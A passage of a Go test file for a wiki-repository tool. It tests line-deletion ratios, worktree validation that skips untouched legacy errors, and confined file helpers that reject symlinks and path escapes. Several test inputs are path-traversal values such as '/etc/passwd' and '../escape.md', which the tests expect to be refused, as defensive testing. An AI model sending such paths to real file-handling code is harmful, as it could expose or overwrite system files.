		if err := WriteFileAtomic(sym, []byte("overwrite\n")); err == nil {
			t.Fatal("expected WriteFileAtomic to refuse overwriting symlink")
		}
	}

	// 7. ComputeLineDeletionRatio direct unit checks.
	if got := ComputeLineDeletionRatio(nil, []byte("a\n")); got != 0 {
		t.Fatalf("empty old deletion ratio = %v, want 0", got)
	}
	if got := ComputeLineDeletionRatio([]byte("\n   \n\t\n"), []byte("")); got != 0 {
		t.Fatalf("whitespace-only old deletion ratio = %v, want 0", got)
	}
	if got := ComputeLineDeletionRatio([]byte("a\nb\nc\nd\n"), []byte("a\nc\nnew\n")); got != 0.5 {
		t.Fatalf("partial deletion ratio = %v, want 0.5", got)
	}
	if got := ComputeLineDeletionRatio([]byte("dup\ndup\n"), []byte("dup\n")); got != 0.5 {
		t.Fatalf("duplicate line deletion ratio = %v, want 0.5", got)
	}
	if got := ComputeLineDeletionRatio([]byte("a\nb\n"), nil); got != 1.0 {
		t.Fatalf("full deletion ratio = %v, want 1.0", got)
	}
}

func TestV9Audit_P14_ValidateWorktreeChangesIgnoresUntouchedLegacyErrors(t *testing.T) {
	pol := schema.DefaultPolicy()
	repo := t.TempDir()

	// Untouched legacy broken page (invalid frontmatter + missing H1 + bad slug).
	writeFile(t, repo, "wiki/concepts/Legacy_Bad.md", []byte("not frontmatter\n"))
	// Valid page we actually modify.
	goodBytes := makeWikiPage(t, WikiFrontmatter{
		Aliases: []string{"Good Alias"}, Created: "2026-01-01", Sources: []string{},
		Status: "stub", Summary: "Valid page.", Tags: []string{"ok"}, Title: "Good Page", Type: "concept", Updated: "2026-01-01",
	}, "# Good Page\n\nBody.\n")
	writeFile(t, repo, "wiki/concepts/good-page.md", goodBytes)

	// 1. Modifying good-page.md must NOT fail because of untouched Legacy_Bad.md.
	diags, err := ValidateWorktreeChanges(ValidateChangesOpts{
		RepoRoot: repo,
		Policy:   pol,
		Modified: []string{"wiki/concepts/good-page.md"},
	})
	if err != nil {
		t.Fatal(err)
	}
	if HasErrors(diags) {
		t.Fatalf("ADOPT-P1-4: expected untouched legacy error ignored, got %+v", diags)
	}

	// 2. Editing Legacy_Bad.md itself MUST still fail.
	diagsSelf, err := ValidateWorktreeChanges(ValidateChangesOpts{
		RepoRoot: repo,
		Policy:   pol,
		Modified: []string{"wiki/concepts/Legacy_Bad.md"},
	})
	if err != nil || !HasErrors(diagsSelf) {
		t.Fatalf("ADOPT-P1-4: expected editing broken file to fail, got %+v (%v)", diagsSelf, err)
	}

	// 3. Alias collision between touched page and untouched valid page MUST still fail regardless of sort order.
	writeFile(t, repo, "wiki/entities/aaa-untouched.md", makeWikiPage(t, WikiFrontmatter{
		Aliases: []string{"Shared Name"}, Created: "2026-01-01", Sources: []string{},
		Status: "stub", Summary: "Untouched entity.", Tags: []string{"ok"}, Title: "AAA Untouched", Type: "entity", Updated: "2026-01-01",
	}, "# AAA Untouched\n\nBody.\n"))
	writeFile(t, repo, "wiki/entities/zzz-touched.md", makeWikiPage(t, WikiFrontmatter{
		Aliases: []string{"Shared Name"}, Created: "2026-01-01", Sources: []string{},
		Status: "stub", Summary: "Touched entity.", Tags: []string{"ok"}, Title: "ZZZ Touched", Type: "entity", Updated: "2026-01-01",
	}, "# ZZZ Touched\n\nBody.\n"))
	diagsAlias, err := ValidateWorktreeChanges(ValidateChangesOpts{
		RepoRoot: repo,
		Policy:   pol,
		Modified: []string{"wiki/entities/aaa-untouched.md"},
	})
	if err != nil || !HasErrors(diagsAlias) {
		t.Fatalf("ADOPT-P1-4: expected alias collision involving touched page to fail, got %+v (%v)", diagsAlias, err)
	}

	// 4. Symlink anywhere in repo MUST still fail.
	symPath := filepath.Join(repo, "wiki", "concepts", "sym.md")
	if err := os.Symlink(filepath.Join(repo, "wiki", "concepts", "good-page.md"), symPath); err == nil {
		diagsSym, err := ValidateWorktreeChanges(ValidateChangesOpts{
			RepoRoot: repo,
			Policy:   pol,
			Modified: []string{"wiki/concepts/good-page.md"},
		})
		if err != nil || !HasErrors(diagsSym) {
			t.Fatalf("ADOPT-P1-4: expected symlink anywhere to still fail, got %+v (%v)", diagsSym, err)
		}
	}

	// 5. Confined os.OpenRoot helpers reject traversal, absolute paths, and parent directory symlinks.
	confinedRepo := t.TempDir()
	outside := t.TempDir()
	if err := WriteFileAtomicUnder(confinedRepo, "wiki/entities/ok.md", []byte("# OK\n")); err != nil {
		t.Fatalf("WriteFileAtomicUnder failed: %v", err)
	}
	if data, err := ReadRegularFileUnder(confinedRepo, "wiki/entities/ok.md"); err != nil || string(data) != "# OK\n" {
		t.Fatalf("ReadRegularFileUnder = (%q, %v)", string(data), err)
	}
	for _, bad := range []string{"", "/etc/passwd", "../escape.md", "wiki/../../escape.md", "."} {
		if err := WriteFileAtomicUnder(confinedRepo, bad, []byte("x")); err == nil {
			t.Errorf("expected WriteFileAtomicUnder(%q) rejected", bad)
		}
		if _, err := ReadRegularFileUnder(confinedRepo, bad); err == nil {
			t.Errorf("expected ReadRegularFileUnder(%q) rejected", bad)
		}
		if err := RemoveRegularFileUnder(confinedRepo, bad); err == nil {
			t.Errorf("expected RemoveRegularFileUnder(%q) rejected", bad)
		}
	}
	if err := os.Symlink(outside, filepath.Join(confinedRepo, "wiki", "indices")); err == nil {
		if err := WriteFileAtomicUnder(confinedRepo, "wiki/indices/entities.md", []byte("x")); err == nil {
			t.Fatal("expected WriteFileAtomicUnder to reject symlinked parent dir")
		}
		if _, err := ReadRegularFileUnder(confinedRepo, "wiki/indices/entities.md"); err == nil {
			t.Fatal("expected ReadRegularFileUnder to reject symlinked parent dir")
		}
		if err := RemoveRegularFileUnder(confinedRepo, "wiki/indices/entities.md"); err == nil {
			t.Fatal("expected RemoveRegularFileUnder to reject symlinked parent dir")
		}
	}
	if err := RemoveRegularFileUnder(confinedRepo, "wiki/entities/ok.md"); err != nil {
		t.Fatalf("RemoveRegularFileUnder valid file failed: %v", err)
	}
}
